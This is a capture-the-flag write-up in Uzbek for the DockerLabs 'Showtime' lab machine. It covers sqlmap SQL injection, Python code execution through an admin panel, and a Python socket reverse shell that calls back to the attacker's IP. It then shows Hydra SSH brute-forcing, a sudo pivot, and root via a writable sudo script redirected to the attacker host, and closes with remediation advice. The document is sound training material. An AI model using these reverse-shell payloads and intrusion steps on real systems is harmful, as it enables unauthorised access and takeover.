# 🎰 Showtime — CTF | DockerLabs

> _"Place your bets... the house always wins."_

[DockerLabs](https://dockerlabs.es/) platformasidagi zaif **Showtime** mashinasi uchun writeup. Dastlabki rekognossirovkadan **root** huquqini qo'lga kiritishgacha bo'lgan to'liq yo'l.

|  |  |
|---|---|
| **Platforma** | DockerLabs |
| **Qiyinlik** | O'rta |
| **Texnikalar** | SQL injection (sqlmap) · Python RCE · Reverse shell · SSH brute force · `sudo`/posh pivot · Yoziladigan root skript privesc |
| **Nishon IP** | `172.17.0.2` |
| **Hujumchi IP** | `172.17.0.1` |

* * *

## 📑 Mundarija

1. [Rekognossirovka](#-1-rekognossirovka)
2. [Veb-enumeratsiya](#-2-veb-enumeratsiya)
3. [SQL injection](#-3-sql-injection)
4. [Ekspluatatsiya — Python RCE](#-4-ekspluatatsiya--python-rce)
5. [Interaktiv shell (www-data)](#-5-interaktiv-shell-www-data)
6. [O'lja — GTA kodlari parol ro'yxati](#-6-olja--gta-kodlari-parol-royxati)
7. [www-data → joe (SSH brute force)](#-7-www-data--joe-ssh-brute-force)
8. [joe → luciano (sudo posh)](#-8-joe--luciano-sudo-posh)
9. [luciano → root (yoziladigan sudo skript)](#-9-luciano--root-yoziladigan-sudo-skript)
10. [Hujum zanjiri](#-hujum-zanjiri)
11. [Himoya choralari](#-himoya-choralari)
12. [Manbalar](#-manbalar)

* * *

## 🔍 1. Rekognossirovka

Nishonni xizmatlar bo'yicha skanerlashdan boshlaymiz.

```bash
nmap -sV -sC 172.17.0.2
```

![nmap skanerlash](assets/01-nmap.png)

Ikkita port ochiq:

- **22/tcp** — OpenSSH 9.6p1 (Ubuntu)
- **80/tcp** — Apache 2.4.58, sahifa sarlavhasi `cs`

Hozircha SSH parollari yo'q, shuning uchun kirish yo'li — veb-server.

* * *

## 🌐 2. Veb-enumeratsiya

Sayt — kazino mavzusidagi bosh sahifa bo'lib, faqat bitta **PLAY NOW** tugmasi bor.

![kazino sayti](assets/02-website.png)

Bosh sahifada hujum qilish uchun hech narsa yo'q, lekin atrofni ko'zdan kechirganda `/login_page/` manzilidagi login paneli topiladi.

```
http://172.17.0.2/login_page/auth.php
```

![login sahifasi](assets/03-login.png)

Ispancha login forma (`Usuario` / `Contraseña`). Har qanday ma'lumot **"ERROR DE CREDENCIALES"** ("ma'lumotlar xato") qaytaradi. Forma `auth.php` ga jo'natadi, shuning uchun birinchi bo'lib uni SQL injection uchun sinaymiz.

* * *

## 💉 3. SQL injection

Login so'rovini Burp orqali jo'natib, xom so'rovni `req.txt` fayliga saqlaymiz. Tanasi `usuario=hello&contraseña=world`.

![burp so'rovini olish](assets/04-burp-request.png)

So'ngra saqlangan so'rovni to'g'ridan-to'g'ri sqlmap ga beramiz:

```bash
sqlmap -r req.txt --batch --dump
```

![sqlmap ishlayapti](assets/05-sqlmap.png)

`usuario` parametri injectionga moyil. sqlmap MySQL ni aniqlaydi va `users` ma'lumotlar bazasini dump qiladi:

![sqlmap dump](assets/06-sqlmap-dump.png)

`usuarios` jadvali:

```
lucas    : 123321123321
santiago : 123456123456
joe      : MiClaveEsInhackeable
```

> ⚠ **Muhim tafsilot:** `MiClaveEsInhackeable` — bu *"Mening parolim buzib bo'lmaydigan"* degani, mavzuga oid hazil. Bular panel ma'lumotlari, **SSH parollari emas** (SSH foydalanuvchisi `joe` ning paroli boshqacha, uni keyinroq topamiz).

* * *

## 💥 4. Ekspluatatsiya — Python RCE

Dump qilingan ma'lumotlar bilan panelga kiramiz va **Administration Panel** ga tushamiz.

```
http://172.17.0.2/login_page/admin-panel.php
```

![admin panel](assets/07-admin-panel.png)

Maydonda to'g'ridan-to'g'ri *"Type a Python command"* yozilgan — nima kiritsak, serverda Python sifatida bajariladi. Kod bajarishni tasdiqlab, `os.system` orqali shellga chiqamiz:

```python
import os; print(os.system('whoami'))
```

![RCE whoami → www-data](assets/08-rce-whoami.png)

Natija — `www-data`. Bizda veb-foydalanuvchi sifatida masofaviy kod bajarish (RCE) bor.

* * *

## 🐚 5. Interaktiv shell (www-data)

Veb-forma noqulay, shuning uchun to'liq reverse shell olamiz. Bash `/dev/tcp` bir qatorligi va env-var li Python bir qatorligi ishlamadi, lekin oddiy Python socket payloadi ishladi:

```python
import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("172.17.0.1",4242));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")
```

![reverse shell payloadlar](assets/09-revshell-payloads.png)

Uni `os.system(...)` ichiga o'rab / panel orqali ishga tushiramiz, listener esa kutib turadi:

```bash
nc -lvnp 4242
```

![www-data shell qo'lga kiritildi](assets/10-www-data-shell.png)

Listener ulanishni qabul qiladi. Endi biz konteyner ichida **`www-data`** sifatidamiz.

* * *

## 🎮 6. O'lja — GTA kodlari parol ro'yxati

`/tmp` ni enumeratsiya qilganda root egaligidagi yashirin fayl ko'zga tashlanadi:

```bash
ls -la /tmp
head /tmp/.hidden_text.txt
```

![/tmp dagi GTA kodlari](assets/11-gta-cheats.png)

Fayl *"Martin, esta es mi lista de mis trucos favoritos de gta sa:"* (*"Martin, bu mening GTA SA dagi sevimli kodlarim ro'yxati"*) deb boshlanadi va ortidan **GTA San Andreas cheat kodlari** keladi — `HESOYAM`, `UZUMYMW`, `JUMPJET`, `LXGIWYL` … Bu — yashiringan parol ro'yxati.

Keyin qaysi foydalanuvchilar borligini tekshiramiz:

```bash
ls -la /home/
```

![home foydalanuvchilari](assets/12-home-users.png)

Uchta foydalanuvchi: **`joe`**, **`luciano`**, `ubuntu`.

> ⚠ **Muhim tafsilot:** Kodlar bosh harflarda, shuning uchun butun ro'yxatni kichik harflarga o'tkazib, foydalanish mumkin bo'lgan wordlist yasaymiz:
> ```bash
> tr "A-Z" "a-z" < pass.txt > pass_lower.txt
> ```

![kichik harfli wordlist](assets/13-wordlist.png)

* * *

## 🔑 7. www-data → joe (SSH brute force)

Kod-kodli wordlist va ma'lum foydalanuvchi `joe` bilan SSH ni brute force qilamiz:

```bash
hydra -l joe -P pass_lower.txt ssh://172.17.0.2
```

![hydra joe parolini topdi](assets/14-hydra-joe.png)

Parol topildi: **`chittychittybangbang`**. `ssh joe@172.17.0.2` bilan kiramiz.

* * *

## 🪜 8. joe → luciano (sudo posh)

joe sifatida sudo huquqlarini tekshiramiz:

```bash
sudo -l
```

joe `/bin/posh` ni parolsiz **luciano** sifatida ishga tushira oladi:

```
User joe may run the following commands on 7fe4c018056d:
    (luciano) NOPASSWD: /bin/posh
```

Shunchaki uni ishga tushiramiz va luciano sifatida shellga tushamiz:

```bash
sudo --user=luciano /bin/posh
whoami   # luciano
```

![joe → luciano posh orqali](assets/15-joe-posh-luciano.png)

> ⚠ **Muhim tafsilot:** `posh` (Policy-compliant Ordinary SHell) — bu haqiqiy shell; uni `sudo` orqali boshqa foydalanuvchi sifatida ishga tushirish shunchaki o'sha foydalanuvchining sessiyasini beradi. Hech qanday escape hiylasi kerak emas; noto'g'ri sozlamaning o'zi — bu `sudo` qoidasi.

* * *

## 👑 9. luciano → root (yoziladigan sudo skript)

luciano sifatida yana sudo ni tekshiramiz:

```bash
sudo -l
more /home/luciano/script.sh
```

![luciano sudo + skript](assets/16-luciano-sudo-script.png)

luciano bitta skriptni parolsiz **root** sifatida ishga tushira oladi:

```
User luciano may run the following commands on 7fe4c018056d:
    (root) NOPASSWD: /bin/bash /home/luciano/script.sh
```

Skript — `192.168.1.100:4444` ga yo'naltirilgan reverse shell, **va fayl luciano egaligida**, demak uni qayta yoza olamiz. Uni o'z Docker xostimizga (`172.17.0.1`) yo'naltiramiz:

```bash
sed -i 's/192.168.1.100/172.17.0.1/' /home/luciano/script.sh
```

![skript IP sini tahrirlash](assets/17-sed-edit.png)

> ⚠ **Muhim tafsilot:** Bu — klassik *sudo orqali root sifatida ishlaydigan yoziladigan skript* kamchiligi. `sudo` qoidasi aniq yo'lni belgilaydi, lekin o'sha yo'l luciano egaligida — shuning uchun root nimani bajarishini biz nazorat qilamiz. Biz faqat callback IP ni o'zgartiramiz va 4444 portini saqlaymiz.

So'ng listener ishga tushirib, skriptni sudo orqali bajaramiz:

```bash
# listener
nc -lvnp 4444
# luciano sifatida
sudo /bin/bash /home/luciano/script.sh
```

![root shell](assets/18-root.png)

Skript root sifatida ishlaydi va qayta ulanadi:

```
# id
uid=0(root) gid=0(root) groups=0(root)
```

🎉 **Biz root bo'ldik!** Mashina egallab olindi.

* * *

## 🧩 Hujum zanjiri

```
auth.php da SQLi  ──►  panel ma'lumotlari  ──►  admin-panel.php Python RCE (www-data)
                                                     │
                                                     ▼
                         Python reverse shell  ──►  www-data shell
                                                     │
                                                     ▼
            /tmp GTA kodlari → wordlist + hydra  ──►  joe (SSH)
                                                     │
                                                     ▼
                  sudo -u luciano /bin/posh  ──►  luciano
                                                     │
                                                     ▼
       yoziladigan root sudo skript (IP tahriri)  ──►  🏁 ROOT
```

* * *

## 🛡 Himoya choralari

| Kamchilik | Tavsiya |
|---|---|
| `auth.php` dagi SQL injection | Parametrlashtirilgan so'rovlar / prepared statement ishlating; SQL ni foydalanuvchi kiritmasidan qurmang |
| Ma'lumotlar bazasida ochiq parollar | Ochiq matn emas, tuzlangan (salted) parol xeshlarini saqlang |
| Panel foydalanuvchi Python kodini bajaradi (`exec`/`os.system`) | Foydalanuvchi kiritmasini hech qachon kod sifatida bajarmang; "komanda bajarish" panelini butunlay olib tashlang |
| `/tmp` da qoldirilgan maxfiy kod ro'yxati | Parol materialini diskda qoldirmang; `/tmp` hamma o'qiy oladigan joy |
| Zaif, taxmin qilsa bo'ladigan SSH paroli | Kuchli parollarni talab qiling va SSH ni rate-limit qiling / faqat kalit bilan kirishga ruxsat bering |
| Boshqa foydalanuvchi sifatida interaktiv shellga (`posh`) `sudo` | Shelllarga `sudo` bermang; bu to'g'ridan-to'g'ri lateral harakat yo'li |
| Foydalanuvchi yoza oladigan skriptga `sudo` | `sudo` qoidasining nishoni root egaligida va chaqiruvchi tomonidan yozib bo'lmaydigan bo'lishi kerak |

* * *

## 📚 Manbalar

- [GTFOBins — sudo](https://gtfobins.github.io/gtfobins/sudo/)
- [PayloadsAllTheThings — SQL injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection)
- [sqlmap](https://sqlmap.org/)
- [DockerLabs](https://dockerlabs.es/)
